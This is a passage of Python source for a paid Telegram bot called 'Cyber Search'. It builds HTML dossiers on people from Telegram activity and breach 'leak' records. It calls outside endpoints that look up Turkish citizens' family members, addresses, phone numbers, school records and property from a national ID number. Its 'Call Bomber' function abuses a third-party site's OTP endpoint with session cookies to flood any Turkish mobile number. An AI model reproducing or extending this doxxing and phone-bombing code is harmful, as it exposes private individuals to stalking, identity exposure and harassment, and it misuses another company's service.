        focus_keys=("passport", "паспорт", "series", "номер", "issued", "birth"),
    )


def _mobius_html_svc_inn(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "inn",
        "INN", "📄 INN HTML",
        focus_keys=("inn", "инн", "ogrn", "company", "tax"),
    )


def _mobius_html_svc_social(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "social",
        "Sosyal Medya", "🎵 TikTok / IG / OK HTML",
        focus_keys=("tiktok", "instagram", "ok.ru", "username", "followers", "url"),
    )


def _mobius_html_svc_docs(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "docs",
        "Sürücü / SNILS", "📄 Belge HTML",
        focus_keys=("snils", "снилс", "vu", "driver", "license", "document"),
    )


def _mobius_html_svc_net(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "net",
        "Domain / IP", "🌐 Domain / IP HTML",
        focus_keys=("domain", "ip", "host", "dns", "whois", "домен"),
    )


def _mobius_html_svc_realty(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "realty",
        "Gayrimenkul", "🏚 Gayrimenkul HTML",
        focus_keys=("address", "adr", "kadastro", "cadastr", "street", "город", "адрес"),
    )


def _mobius_html_svc_company(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "company",
        "Tüzel kişi", "🏢 Tüzel Kişi HTML",
        focus_keys=("ogrn", "inn", "company", "director", "organization", "kpp"),
    )


def _mobius_html_svc_auto(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "auto",
        "Otomatik / Araç", "🔍 Otomatik HTML",
        focus_keys=("plate", "vin", "car", "auto", "brand", "model", "госномер"),
    )


def _mobius_html_telegram(resp, aranan, search_type=None):
    """SADECE Telegram sorgusu için özel HTML sayfa."""
    if not isinstance(resp, dict):
        resp = {"raw": str(resp)}

    tip = _MOBIUS_TYPE_LABEL.get(search_type, search_type or "Telegram")
    elapsed = resp.get("elapsed_seconds")
    count = resp.get("results_count")
    kind = resp.get("kind") or resp.get("type") or "tg"
    now = datetime.now().strftime("%d.%m.%Y %H:%M")
    CSS, JS = _mobius_css_js()
    data = _mobius_normalize(resp)
    profile = data["profile"]
    groups = data["groups"]
    messages = data["messages"]
    gifts = data["gifts"]
    leaks = data["leaks"]
    names = data["names"]
    usernames = data["usernames"]

    def esc(x):
        return html.escape(str(x) if x is not None else "")

    uid = profile.get("user_id") or ""
    uname = str(profile.get("username") or "").lstrip("@")
    if uname.isdigit() and str(uid) and uname == str(uid):
        uname = ""
    first = profile.get("first_name") or ""
    last = profile.get("last_name") or ""
    display = (str(first) + " " + str(last)).strip() or (uname and ("@" + uname)) or str(aranan)
    bio = profile.get("bio") or ""
    phone = profile.get("phone") or ""
    if str(phone).lower() in ("none", "null", "-"):
        phone = ""

    n_groups = len(groups)
    n_msgs = len(messages)
    try:
        if profile.get("chats_count") is not None:
            n_groups = max(n_groups, int(re.sub(r"\D", "", str(profile.get("chats_count"))) or 0) or n_groups)
    except Exception:
        pass
    try:
        if profile.get("messages_count") is not None:
            n_msgs = max(n_msgs, int(re.sub(r"\D", "", str(profile.get("messages_count"))) or 0) or n_msgs)
    except Exception:
        pass

    first_msg = profile.get("first_message") or ""
    last_msg = profile.get("last_message") or ""
    top, top_n = None, -1
    for g in groups:
        try:
            c = int(re.sub(r"\D", "", str(g.get("messages") or "")) or 0)
        except Exception:
            c = 0
        if c > top_n:
            top_n, top = c, g

    initials = "?"
    for ch in str(display):
        if ch.isalnum():
            initials = ch.upper()
            break

    chips = []
    if uid:
        chips.append("<span class='chip'>ID <b>" + esc(uid) + "</b></span>")
    if uname:
        chips.append("<span class='chip'><a href='https://t.me/" + esc(uname) + "'>@" + esc(uname) + "</a></span>")
    if phone:
        chips.append("<span class='chip'>" + esc(phone) + "</span>")

    def fact(label, value_html):
        if not value_html:
            return ""
        return (
            "<div class='fact'><span class='l caps'>" + esc(label) + "</span>"
            "<span class='v'>" + value_html + "</span></div>"
        )

    period = ""
    if first_msg or last_msg:
        period = esc(str(first_msg)[:19]) + " → " + esc(str(last_msg)[:19])
    most = ""
    if top:
        most = esc(top.get("title") or "") + (" · " + str(top_n) + " mesaj" if top_n >= 0 else "")

    def card_group(g):
        title = g.get("title") or "—"
        un = (g.get("username") or "").lstrip("@")
        href = ("https://t.me/" + un) if un else ""
        t = esc(title)
        if href:
            t = "<a href='" + esc(href) + "'>" + t + "</a>"
        meta = []
        if g.get("messages") is not None:
            meta.append("<b>mesaj:</b> " + esc(g.get("messages")))
        if g.get("first"):
            meta.append("<b>ilk:</b> " + esc(str(g.get("first"))[:19]))
        if g.get("last"):
            meta.append("<b>son:</b> " + esc(str(g.get("last"))[:19]))
        return (
            "<div class='card-row'><div class='title'>" + t + "</div>"
            + (("<div class='handle'>@" + esc(un) + "</div>") if un else "")
            + (("<div class='meta'>" + " · ".join(meta) + "</div>") if meta else "")
            + "</div>"
        )

    def card_msg(m):
        text = m.get("text") or ""
        chat = m.get("chat") or m.get("title") or ""
        un = (m.get("username") or "").lstrip("@")
        dt = m.get("date") or m.get("timestamp") or ""
        href = ("https://t.me/" + un) if un else ""
        chat_html = esc(chat)
        if href:
            chat_html = "<a href='" + esc(href) + "'>" + chat_html + "</a>"
        return (
            "<div class='card-row'><div class='msg'>" + esc(text) + "</div>"
            "<div class='chatline'>" + chat_html
            + ((" · " + esc(str(dt)[:19])) if dt else "")
            + "</div></div>"
        )

    def card_gift(g):
        return (
            "<div class='card-row'><div class='title'>" + esc(g.get("title") or g.get("name") or "Hediye") + "</div>"
            + "<div class='meta'>" + esc(json.dumps(g, ensure_ascii=False)) + "</div></div>"
        )

    def card_leak(x):
        if not isinstance(x, dict):
            return "<div class='card-row'><div class='msg'>" + esc(x) + "</div></div>"
        db = x.get("database") or x.get("source") or x.get("db") or "Leak"
        lines = []
        for k, v in x.items():
            if v is None or v == "" or k in ("database", "source", "db"):
                continue
            if isinstance(v, (dict, list)):
                try:
                    v = json.dumps(v, ensure_ascii=False)
                except Exception:
                    v = str(v)
            lines.append("<b>" + esc(str(k)) + ":</b> " + esc(v))
        return (
            "<div class='card-row'><div class='src-tag'>" + esc(db) + "</div>"
            "<div class='meta'>" + "<br>".join(lines) + "</div></div>"
        )

    name_rows = ["<div class='card-row'><div class='title'>" + esc(n) + "</div></div>" for n in names]
    uname_rows = ["<div class='card-row'><div class='title'>@" + esc(u) + "</div></div>" for u in usernames]

    by_chat = {}
    for m in messages:
        key = m.get("chat") or m.get("title") or "?"
        by_chat.setdefault(key, []).append(m)
    by_chat_cards = []
    for chat, ms in by_chat.items():
        cnt = len(ms)
        un = ""
        if ms:
            un = (ms[0].get("username") or "").lstrip("@")
        href = ("https://t.me/" + un) if un else ""
        t = esc(chat)
        if href:
            t = "<a href='" + esc(href) + "'>" + t + "</a>"
        by_chat_cards.append(
            "<div class='card-row'><div class='title'>" + t + "</div>"
            + (("<div class='handle'>@" + esc(un) + "</div>") if un else "")
            + "<div class='meta'><b>mesaj:</b> " + str(cnt) + "</div></div>"
        )

    raw_parts = _mobius_raw_parts(resp)

    facts = (
        fact("Sorgu", esc(aranan))
        + fact("Tip", esc(tip))
        + fact("Şablon", "📟 Telegram HTML")
        + fact("API", esc(kind))
        + fact("Süre", (str(elapsed) + " sn") if elapsed is not None else "")
        + fact("Kayıt", esc(count) if count is not None else "")
        + fact("Biyografi", esc(bio) if bio else "")
        + fact("İlk ve son mesaj", period)
        + fact("En çok yazdığı yer", most)
    )

    def sect(sid, title, n, body):
        return (
            "<details class='sect' id='" + sid + "' open>"
            "<summary class='head'><i class='chev'></i> " + esc(title)
            + " <span class='n'>" + str(n) + "</span></summary>"
            "<div class='fold'>" + body + "</div></details>"
        )

    nav = (
        "<nav class='index' aria-label='Bölümler'><div class='strip'>"
        "<a href='#names'><span>İsimler</span><b>" + str(len(name_rows)) + "</b></a>"
        "<a href='#usernames'><span>Kullanıcı adları</span><b>" + str(len(uname_rows)) + "</b></a>"
        "<a href='#groups'><span>Gruplar</span><b>" + str(len(groups)) + "</b></a>"
        "<a href='#bychat'><span>Sohbete göre</span><b>" + str(len(by_chat_cards)) + "</b></a>"
        "<a href='#messages'><span>Mesajlar</span><b>" + str(len(messages)) + "</b></a>"
        "<a href='#gifts'><span>Hediyeler</span><b>" + str(len(gifts)) + "</b></a>"
        "<a href='#leaks'><span>Leak</span><b>" + str(len(leaks)) + "</b></a>"
        "<a href='#raw'><span>Ham API</span><b>" + str(len(raw_parts)) + "</b></a>"
        "</div></nav>"
    )

    doc = (
        "<!doctype html><html lang='tr'><head>"
        "<meta charset='utf-8'>"
        "<meta name='viewport' content='width=device-width, initial-scale=1'>"
        "<title>Cyber Search — Telegram — " + esc(display) + "</title>"
        "<style>" + CSS + "</style></head><body>"
        "<header class='top'><div class='wrap'>"
        "<span class='brand'><span class='word'>Cyber Search</span></span>"
        "<input class='find' id='q' type='search' placeholder='Raporda ara' autocomplete='off' spellcheck='false'>"
        "<button class='theme' id='theme' type='button'>Tema</button>"
        "</div></header>"
        "<div class='wrap page'>"
        "<p class='caps kicker'>Telegram OSINT · " + esc(now) + "</p>"
        "<section class='hero'><div class='who'>"
        "<div class='sigil'>" + esc(initials) + "</div>"
        "<div class='names'><h1>" + esc(display) + "</h1>"
        "<div class='chips'>" + "".join(chips) + "</div></div></div>"
        "<div class='tiles'>"
        "<div class='tile'><span class='n'>" + str(n_groups) + "</span><span class='l caps'>grup</span></div>"
        "<div class='tile'><span class='n'>" + str(n_msgs) + "</span><span class='l caps'>mesaj</span></div>"
        "<div class='tile'><span class='n'>" + str(len(gifts)) + "</span><span class='l caps'>hediye</span></div>"
        "<div class='tile'><span class='n'>" + str(len(leaks)) + "</span><span class='l caps'>leak</span></div>"
        "</div>"
        "<div class='facts'>" + facts + "</div>"
        "</section>"
        + nav
        + "<main>"
        + sect("names", "İsim geçmişi", len(name_rows), "<div class='card-list'>" + "".join(name_rows) + "</div>")
        + sect("usernames", "Kullanıcı adı geçmişi", len(uname_rows), "<div class='card-list'>" + "".join(uname_rows) + "</div>")
        + sect("groups", "Gruplar", len(groups), "<div class='card-list'>" + "".join(card_group(g) for g in groups) + "</div>")
        + sect("bychat", "Sohbete göre mesaj", len(by_chat_cards), "<div class='card-list'>" + "".join(by_chat_cards) + "</div>")
        + sect("messages", "Mesajlar", len(messages), "<div class='card-list'>" + "".join(card_msg(m) for m in messages) + "</div>")
        + sect("gifts", "Hediyeler / NFT", len(gifts), "<div class='card-list'>" + "".join(card_gift(g) for g in gifts) + "</div>")
        + sect("leaks", "Leak / Breach", len(leaks), "<div class='card-list'>" + "".join(card_leak(x) for x in leaks) + "</div>")
        + sect("raw", "Ham API kaynakları", len(raw_parts), "".join(raw_parts))
        + "</main>"
        "<p class='caps' style='margin-top:40px;text-align:center'>Cyber Search · Telegram OSINT · @dijitaliz</p>"
        "</div><script>" + JS + "</script></body></html>"
    )
    return doc


def _process_mobius_search(msg, bot_instance, search_type=None):
    uid = msg.from_user.id
    query = (msg.text or "").strip()
    if not query:
        bot_instance.reply_to(msg, "❌ Geçersiz sorgu!")
        return
    if query.lower() in ("iptal", "cancel", "q", "çık", "cik"):
        bot_instance.reply_to(msg, "✅ İptal edildi.")
        return
    allowed, source = mobius_can_query(uid)
    if not allowed:
        bot_instance.reply_to(msg, mobius_no_balance_text(uid), reply_markup=mobius_packages_kb(), parse_mode="HTML")
        return
    api_map = globals().get("_MOBIUS_API_TYPE") or {}
    raw_type = search_type or "auto"
    mapped = api_map.get(raw_type, raw_type)
    st = mapped if mapped not in (None, "auto") else None
    tip = _MOBIUS_TYPE_LABEL.get(raw_type, "Otomatik")
    wait = bot_instance.reply_to(
        msg,
        "⏳ <b>Cyber Search OSINT taranıyor...</b>\n"
        "🎯 <code>" + html.escape(query) + "</code>\n"
        "📂 Tip: <b>" + html.escape(tip) + "</b>\n"
        "<i>HTML rapor hazırlanacak</i>",
        parse_mode="HTML",
    )
    code, data = mobius_search(query, st)
    if code != 200 or not isinstance(data, dict):
        err = data.get("error") if isinstance(data, dict) else data
        try:
            bot_instance.edit_message_text(
                "❌ <b>Sorgu başarısız</b>\nHTTP: <code>" + str(code) + "</code>\n" + html.escape(str(err)[:400]),
                msg.chat.id, wait.message_id, parse_mode="HTML",
            )
        except Exception:
            bot_instance.send_message(msg.chat.id, "❌ HTTP " + str(code) + ": " + str(err))
        return
    mobius_use_query(uid)
    try:
        html_doc = mobius_build_html_report(data, query, search_type=search_type or "auto")
    except Exception as e:
        print("[MOBIUS HTML]", e)
        import traceback
        traceback.print_exc()
        try:
            bot_instance.edit_message_text(
                "❌ Rapor hatası:\n<code>" + html.escape(str(e)[:300]) + "</code>",
                msg.chat.id, wait.message_id, parse_mode="HTML",
            )
        except Exception:
            pass
        return

    safe_q = re.sub(r"[^\w\-@.]+", "_", str(query))[:40] or "query"
    fname = "osint_" + safe_q + "_" + datetime.now().strftime("%Y%m%d_%H%M%S") + ".html"
    try:
        import io
        bio = io.BytesIO(html_doc.encode("utf-8"))
        bio.name = fname
        try:
            bot_instance.delete_message(msg.chat.id, wait.message_id)
        except Exception:
            pass
        rc = data.get("results_count")
        tip_s = _MOBIUS_TYPE_LABEL.get(search_type or "auto", "Auto")
        caption = (
            "📁 <b>Telegram OSINT Raporu</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "🎯 <code>" + html.escape(query) + "</code>\n"
            "📂 " + html.escape(str(tip_s)) + "\n"
            "📊 Kaynak: <b>" + str(rc if rc is not None else "—") + "</b>\n"
            "⏱ " + str(data.get("elapsed_seconds", "—")) + " sn\n\n"
            "<i>HTML dosyasını indir → tarayıcıda aç</i>"
        )
        bot_instance.send_document(msg.chat.id, bio, caption=caption, parse_mode="HTML")
    except Exception as e:
        print("[MOBIUS SEND HTML]", e)
        try:
            bot_instance.send_message(msg.chat.id, "❌ HTML gönderilemedi: " + str(e))
        except Exception:
            pass
    free_left = max(0, MOBIUS_FREE_LIMIT - mobius_get_free_used(uid))
    bot_instance.send_message(
        msg.chat.id,
        "✅ Rapor hazır · 🆓 " + str(free_left) + "/" + str(MOBIUS_FREE_LIMIT) + " · 💰 " + str(mobius_get_balance(uid)),
        reply_markup=mobius_kb(uid),
    )


def _admin_mobius_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0]); amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    add_user(target, "", "")
    mobius_init_user(target)
    mobius_add_balance(target, amount)
    bal = mobius_get_balance(target)
    bot_instance.reply_to(msg, f"✅ +{amount} TG-OSINT: <code>{target}</code>\n💰 Bakiye: <b>{bal}</b>", parse_mode="HTML")
    try:
        bot_instance.send_message(target, f"🎁 Admin sana <b>+{amount}</b> Telegram OSINT hakkı verdi!\n💰 Bakiye: <b>{bal}</b>", parse_mode="HTML")
    except Exception:
        pass

def _admin_mobius_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0]); amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    new_bal = max(0, mobius_get_balance(target) - amount)
    mobius_set(target, "query_balance", new_bal)
    bot_instance.reply_to(msg, f"✅ -{amount} TG-OSINT: <code>{target}</code>\n💰 Yeni: <b>{new_bal}</b>", parse_mode="HTML")


# ajax.ink / ajaxsystems.fun — key zorunlu
TURKIYE_MAINTENANCE = False  # True = kullanıcıya bakımdadır
TURKIYE_API_KEY = os.getenv("TURKIYE_API_KEY", "").strip()
TURKIYE_API_BASE = os.getenv("TURKIYE_API_BASE", "https://api.ajaxsystems.fun").rstrip("/")

# Yeni API kombinasyonu (ajaxsystems.fun)
APILER = {
    "tc":        ("🆔 TC Sorgu",       "https://api.ajaxsystems.fun/tc.php?tc={tc}",                     "tc",   "TC (11 hane)"),
    "tcpro":     ("🔍 TC Pro",         "https://api.ajaxsystems.fun/tcpro.php?tc={tc}",                  "tc",   "TC (11 hane)"),
    "adsoyad":   ("👤 Ad Soyad",       "https://api.ajaxsystems.fun/adsoyad.php?ad={ad}&soyad={soyad}",  "ad",   "Ad Soyad (Ali Veli) veya Ad Soyad,İl,İlçe"),
    "aile":      ("👨‍👩‍👧 Aile",           "https://api.ajaxsystems.fun/aile.php?tc={tc}",                   "tc",   "TC (11 hane)"),
    "ailepro":   ("👨‍👩‍👧‍👦 Aile Pro",       "https://api.ajaxsystems.fun/aile.php?tc={tc}",                   "tc",   "TC (11 hane)"),
    "sulale":    ("🌳 Sülale",         "https://api.ajaxsystems.fun/sulale.php?tc={tc}",                 "tc",   "TC (11 hane)"),
    "tcgsm":     ("📱 TC → GSM",       "https://api.ajaxsystems.fun/tcgsm.php?tc={tc}",                  "tc",   "TC (11 hane)"),
    "gsmtc":     ("📞 GSM → TC",       "https://api.ajaxsystems.fun/gsmtc.php?gsm={gsm}&auth=fire",      "gsm",  "GSM (5xxxxxxxxx)"),
    "eokul":     ("🎓 E-Okul",         "https://api.ajaxsystems.fun/eokul.php?tc={tc}",                  "tc",   "TC (11 hane)"),
    "tapu":      ("🏠 Tapu",           "https://api.ajaxsystems.fun/tapu.php?tc={tc}",                   "tc",   "TC (11 hane)"),
    "adaparsel": ("🗺️ Ada Parsel",     "https://api.ajaxsystems.fun/adaparsel.php?il={il}&ilce={ilce}",  "ilce", "İl,İlçe (İSTANBUL,KADIKÖY) veya İl,İlçe,Ada,Parsel"),
    "adres":     ("📍 Adres",          "https://api.ajaxsystems.fun/adres.php?tc={tc}",                  "tc",   "TC (11 hane)"),
}

# Geriye uyumluluk + UI etiketleri için
TURKIYE_API = {}
for _k, (_title, _url, _ptype, _hint) in APILER.items():
    icon = _title.split(" ", 1)[0] if " " in _title else "🔍"
    label = _title.split(" ", 1)[1] if " " in _title else _title
    TURKIYE_API[_k] = {
        "path": _url,
        "icon": icon,
        "tr": label,
        "en": label,
        "ar": label,
        "params": [_ptype] if _ptype != "ad" else ["ad", "soyad"],
        "url_template": _url,
        "hint": _hint,
    }


def turkey_request(url, timeout=(10, 45)):
    """Türkiye API GET."""
    headers = {
        "User-Agent": "Mozilla/5.0",
        "Accept": "application/json, text/plain, */*",
    }
    if TURKIYE_API_KEY:
        headers["X-API-Key"] = TURKIYE_API_KEY
    return requests.get(url, headers=headers, timeout=timeout, verify=False)


def turkey_build_url(tool, params: dict) -> str:
    """APILER url_template ile URL oluştur."""
    cfg = TURKIYE_API.get(tool) or {}
    tmpl = cfg.get("url_template") or cfg.get("path") or ""
    if not tmpl:
        return ""
    # placeholder doldur
    try:
        url = tmpl.format(**{k: requests.utils.quote(str(v), safe="") for k, v in params.items()})
    except Exception:
        # eksik param varsa raw replace dene
        url = tmpl
        for k, v in params.items():
            url = url.replace("{" + k + "}", requests.utils.quote(str(v), safe=""))
    # opsiyonel il/ilçe adsoyad için ekle
    if tool == "adsoyad":
        extra = []
        if params.get("il"):
            extra.append(f"il={requests.utils.quote(str(params['il']), safe='')}")
        if params.get("ilce"):
            extra.append(f"ilce={requests.utils.quote(str(params['ilce']), safe='')}")
        if extra:
            sep = "&" if "?" in url else "?"
            url = url + sep + "&".join(extra)
    if TURKIYE_API_KEY and "key=" not in url:
        sep = "&" if "?" in url else "?"
        url = url + sep + "key=" + requests.utils.quote(TURKIYE_API_KEY, safe="")
    return url


TURKEY_PROMPTS = {
    "tr": {
        "tc": "🆔 TC Kimlik Numarası girin (11 haneli):",
        "tcpro": "🔍 TC Kimlik Numarası girin (11 haneli):",
        "adsoyad": "👤 Ad Soyad sorgusu adım adım başlıyor...",
        "aile": "👨‍👩‍👧 TC Kimlik Numarası girin (11 haneli):",
        "ailepro": "👨‍👩‍👧‍👦 TC Kimlik Numarası girin (11 haneli):",
        "sulale": "🌳 TC Kimlik Numarası girin (11 haneli):",
        "tcgsm": "📱 TC Kimlik Numarası girin (11 haneli):",
        "gsmtc": "📞 GSM numarası girin (Örn: 5306524123):",
        "eokul": "🎓 TC Kimlik Numarası girin (11 haneli):",
        "tapu": "🏠 TC Kimlik Numarası girin (11 haneli):",
        "adaparsel": "🗺️ İl,İlçe girin (Örn: İSTANBUL,KADIKÖY):",
        "adres": "📍 TC Kimlik Numarası girin (11 haneli):",
        "vesika": "🪪 Vesika — TC Kimlik Numarası (11 haneli):",
    },
    "en": {
        "tc": "🆔 Enter TC ID (11 digits):", "tcpro": "🔍 Enter TC ID:",
        "adsoyad": "👤 Name query starting...", "aile": "👨‍👩‍👧 Enter TC ID:",
        "ailepro": "👨‍👩‍👧‍👦 Enter TC ID:", "sulale": "🌳 Enter TC ID:",
        "tcgsm": "📱 Enter TC ID:", "gsmtc": "📞 Enter GSM:",
        "eokul": "🎓 Enter TC ID:", "tapu": "🏠 Enter TC ID:",
        "adaparsel": "🗺️ Enter Province,District:", "adres": "📍 Enter TC ID:",
        "vesika": "🪪 Enter TC ID (photo):",
    },
    "ar": {
        "tc": "🆔 أدخل رقم الهوية:", "tcpro": "🔍 أدخل رقم الهوية:",
        "adsoyad": "👤 بدء الاستعلام...", "aile": "👨‍👩‍👧 أدخل رقم الهوية:",
        "ailepro": "👨‍👩‍👧‍👦 أدخل رقم الهوية:", "sulale": "🌳 أدخل رقم الهوية:",
        "tcgsm": "📱 أدخل رقم الهوية:", "gsmtc": "📞 أدخل GSM:",
        "eokul": "🎓 أدخل رقم الهوية:", "tapu": "🏠 أدخل رقم الهوية:",
        "adaparsel": "🗺️ المحافظة,المنطقة:", "adres": "📍 أدخل رقم الهوية:",
        "vesika": "🪪 صورة الهوية:",
    },
}




# ══════════════════════════════════════════════════════════════
#  Call Bomber + TikTok Info
# ══════════════════════════════════════════════════════════════

def callbomber_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO callbomber_users (user_id) VALUES (?)", (user_id,))
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"[CALLBOMBER init] {e}")

def callbomber_get(user_id, col, default=0):
    try:
        callbomber_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"SELECT {col} FROM callbomber_users WHERE user_id=?", (user_id,))
        r = c.fetchone()
        conn.close()
        return r[0] if r and r[0] is not None else default
    except Exception:
        return default

def callbomber_set(user_id, col, val):
    try:
        callbomber_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"UPDATE callbomber_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit()
        conn.close()
        return True
    except Exception as e:
        print(f"[CALLBOMBER set] {e}")
        return False

def callbomber_get_balance(user_id):
    return int(callbomber_get(user_id, "query_balance", 0) or 0)

def callbomber_add_balance(user_id, n):
    callbomber_init_user(user_id)
    bal = callbomber_get_balance(user_id) + int(n)
    callbomber_set(user_id, "query_balance", bal)
    return bal

def is_premium_callbomber(user_id):
    if user_id == ADMIN_ID:
        return True
    try:
        if not _as_int_flag(callbomber_get(user_id, "is_premium", 0)):
            return False
        until = callbomber_get(user_id, "premium_until", "") or ""
        if not until or until in ("lifetime", "omur", "∞"):
            return True
        exp = datetime.strptime(str(until)[:19], "%Y-%m-%d %H:%M:%S")
        if datetime.now() > exp:
            callbomber_set(user_id, "is_premium", 0)
            return False
        return True
    except Exception:
        return False

def set_premium_callbomber(user_id, username="", days=None, stars=0, package_label="Call Bomber"):
    try:
        add_user(user_id, username or "", "")
        callbomber_init_user(user_id)
        now = datetime.now()
        now_s = now.strftime("%Y-%m-%d %H:%M:%S")
        if days is None or days <= 0:
            until = "lifetime"
        else:
            from datetime import timedelta
            until = (now + timedelta(days=int(days))).strftime("%Y-%m-%d %H:%M:%S")
        callbomber_set(user_id, "is_premium", 1)
        callbomber_set(user_id, "premium_until", until)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(
            "INSERT INTO callbomber_purchases (user_id,username,package,queries,stars,date) VALUES (?,?,?,?,?,?)",
            (user_id, username or "", package_label, 0, stars, now_s)
        )
        try:
            c.execute(
                "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
                (user_id, username or "", package_label, stars, now_s)
            )
        except Exception:
            pass
        conn.commit()
        conn.close()
        return True
    except Exception as e:
        print(f"[CALLBOMBER premium] {e}")
        return False

def callbomber_can_use(user_id):
    if user_id == ADMIN_ID or is_premium_callbomber(user_id):
        return True, "premium"
    if callbomber_get_balance(user_id) > 0:
        return True, "balance"
    return False, None

def callbomber_use(user_id):
    if user_id == ADMIN_ID or is_premium_callbomber(user_id):
        total = int(callbomber_get(user_id, "total_queries", 0) or 0) + 1
        callbomber_set(user_id, "total_queries", total)
        return True
    bal = callbomber_get_balance(user_id)
    if bal <= 0:
        return False
    callbomber_set(user_id, "query_balance", bal - 1)
    total = int(callbomber_get(user_id, "total_queries", 0) or 0) + 1
    callbomber_set(user_id, "total_queries", total)
    return True

def callbomber_status_text(user_id):
    if user_id == ADMIN_ID:
        return "Admin — Sinirsiz"
    if is_premium_callbomber(user_id):
        until = callbomber_get(user_id, "premium_until", "") or ""
        if until in ("lifetime", "omur", "∞", ""):
            return "Premium — Omur boyu"
        return f"Premium — {until}"
    return f"Bakiye: {callbomber_get_balance(user_id)} hak"

def callbomber_send_otp(phone):
    """Turkiye (+90 / 05XXXXXXXXX) numarasina Call/OTP istek."""
    raw = re.sub(r"\D", "", str(phone or ""))
    if raw.startswith("90") and len(raw) == 12:
        raw = "0" + raw[2:]
    elif raw.startswith("5") and len(raw) == 10:
        raw = "0" + raw
    if not re.match(r"^05\d{9}$", raw):
        return False, "Gecersiz numara. Format: 05XXXXXXXXX veya +905XXXXXXXXX (TR)"
    payload = json.dumps({"mobileNum": raw, "operationType": 5})
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Mobile Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Accept-Encoding": "gzip, deflate, br",
        "Content-Type": "application/json",
        "x-real-ua": CALLBOMBER_X_REAL_UA if "CALLBOMBER_X_REAL_UA" in globals() else "",
        "language": "TR",
        "authorization": CALLBOMBER_AUTH,
        "merchant": CALLBOMBER_MERCHANT,
        "x-timestamp": str(int(time.time() * 1000)),
        "origin": "https://www.basa18.com",
        "referer": "https://www.basa18.com/m/myAccount/index",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "Cookie": CALLBOMBER_COOKIE if "CALLBOMBER_COOKIE" in globals() else "",
    }
    try:
        r = requests.post(
            CALLBOMBER_API_URL,
            data=payload,
            headers=headers,
            timeout=30,
            verify=False,
        )
        text = (r.text or "").strip()
        try:
            data = r.json() if text else {}
        except Exception:
            data = {"raw": text[:300], "status": r.status_code}
        # session expired
        if isinstance(data, dict):
            err = str(data.get("errorCode") or "")
            msg = str(data.get("message") or data.get("msg") or "")
            if "login" in err.lower() or "session" in err.lower() or "giris" in msg.lower() or "giriş" in msg.lower():
                return False, (
                    "Oturum suresi dolmus (login.not.session). "
                    "CALLBOMBER_COOKIE degerini guncel remember_me / session ile degistir."
                )
            if data.get("success") is False:
                return False, data
        ok = 200 <= r.status_code < 300 and (not isinstance(data, dict) or data.get("success") is not False)
        return ok, data
    except Exception as e:
        return False, str(e)


def callbomber_log(user_id, username, phone, status, detail=""):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(
            "INSERT INTO callbomber_logs (user_id,username,phone,status,detail,date) VALUES (?,?,?,?,?,?)",
            (user_id, username or "", phone, status, str(detail)[:500],
             datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
        )
        conn.commit()
        conn.close()
    except Exception:
        pass

def tiktok_info_lookup(username):
    """TikTok profil bilgisi — once web scrape, yedek tikwm API."""
    username = str(username or "").strip().lstrip("@")
    if not username:
        return False, "Username gerekli"
    headers_web = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9,tr;q=0.8",
    }
    # 1) TikTok web sayfasindan
    try:
        url = f"https://www.tiktok.com/@{quote(username, safe='')}"
        r = requests.get(url, headers=headers_web, timeout=25, verify=False)
        text = r.text or ""
        m = re.search(
            r'<script id="__UNIVERSAL_DATA_FOR_REHYDRATION__"[^>]*>(\{.*?\})</script>',
            text,
        )
        if m:
            payload = json.loads(m.group(1))
            detail = (payload.get("__DEFAULT_SCOPE__") or {}).get("webapp.user-detail") or {}
            uinfo = detail.get("userInfo") or {}
            user = uinfo.get("user") or {}
            stats = uinfo.get("stats") or uinfo.get("statsV2") or {}
            if user.get("uniqueId") or user.get("id"):
                unique_id = user.get("uniqueId") or username
                def _num(v):
                    try:
                        return int(float(str(v).replace(",", "")))
                    except Exception:
                        return 0
                info = {
                    "username": "@" + str(unique_id),
                    "user_id": str(user.get("id") or ""),
                    "name": user.get("nickname") or "—",
                    "verified": "Yes" if user.get("verified") else "No",
                    "private_account": "Yes" if user.get("privateAccount") else "No",
                    "region": user.get("region") or user.get("accountCountry") or "—",
                    "followers": _num(stats.get("followerCount") or stats.get("followerCount")),
                    "following": _num(stats.get("followingCount")),
                    "likes": _num(stats.get("heart") or stats.get("heartCount")),
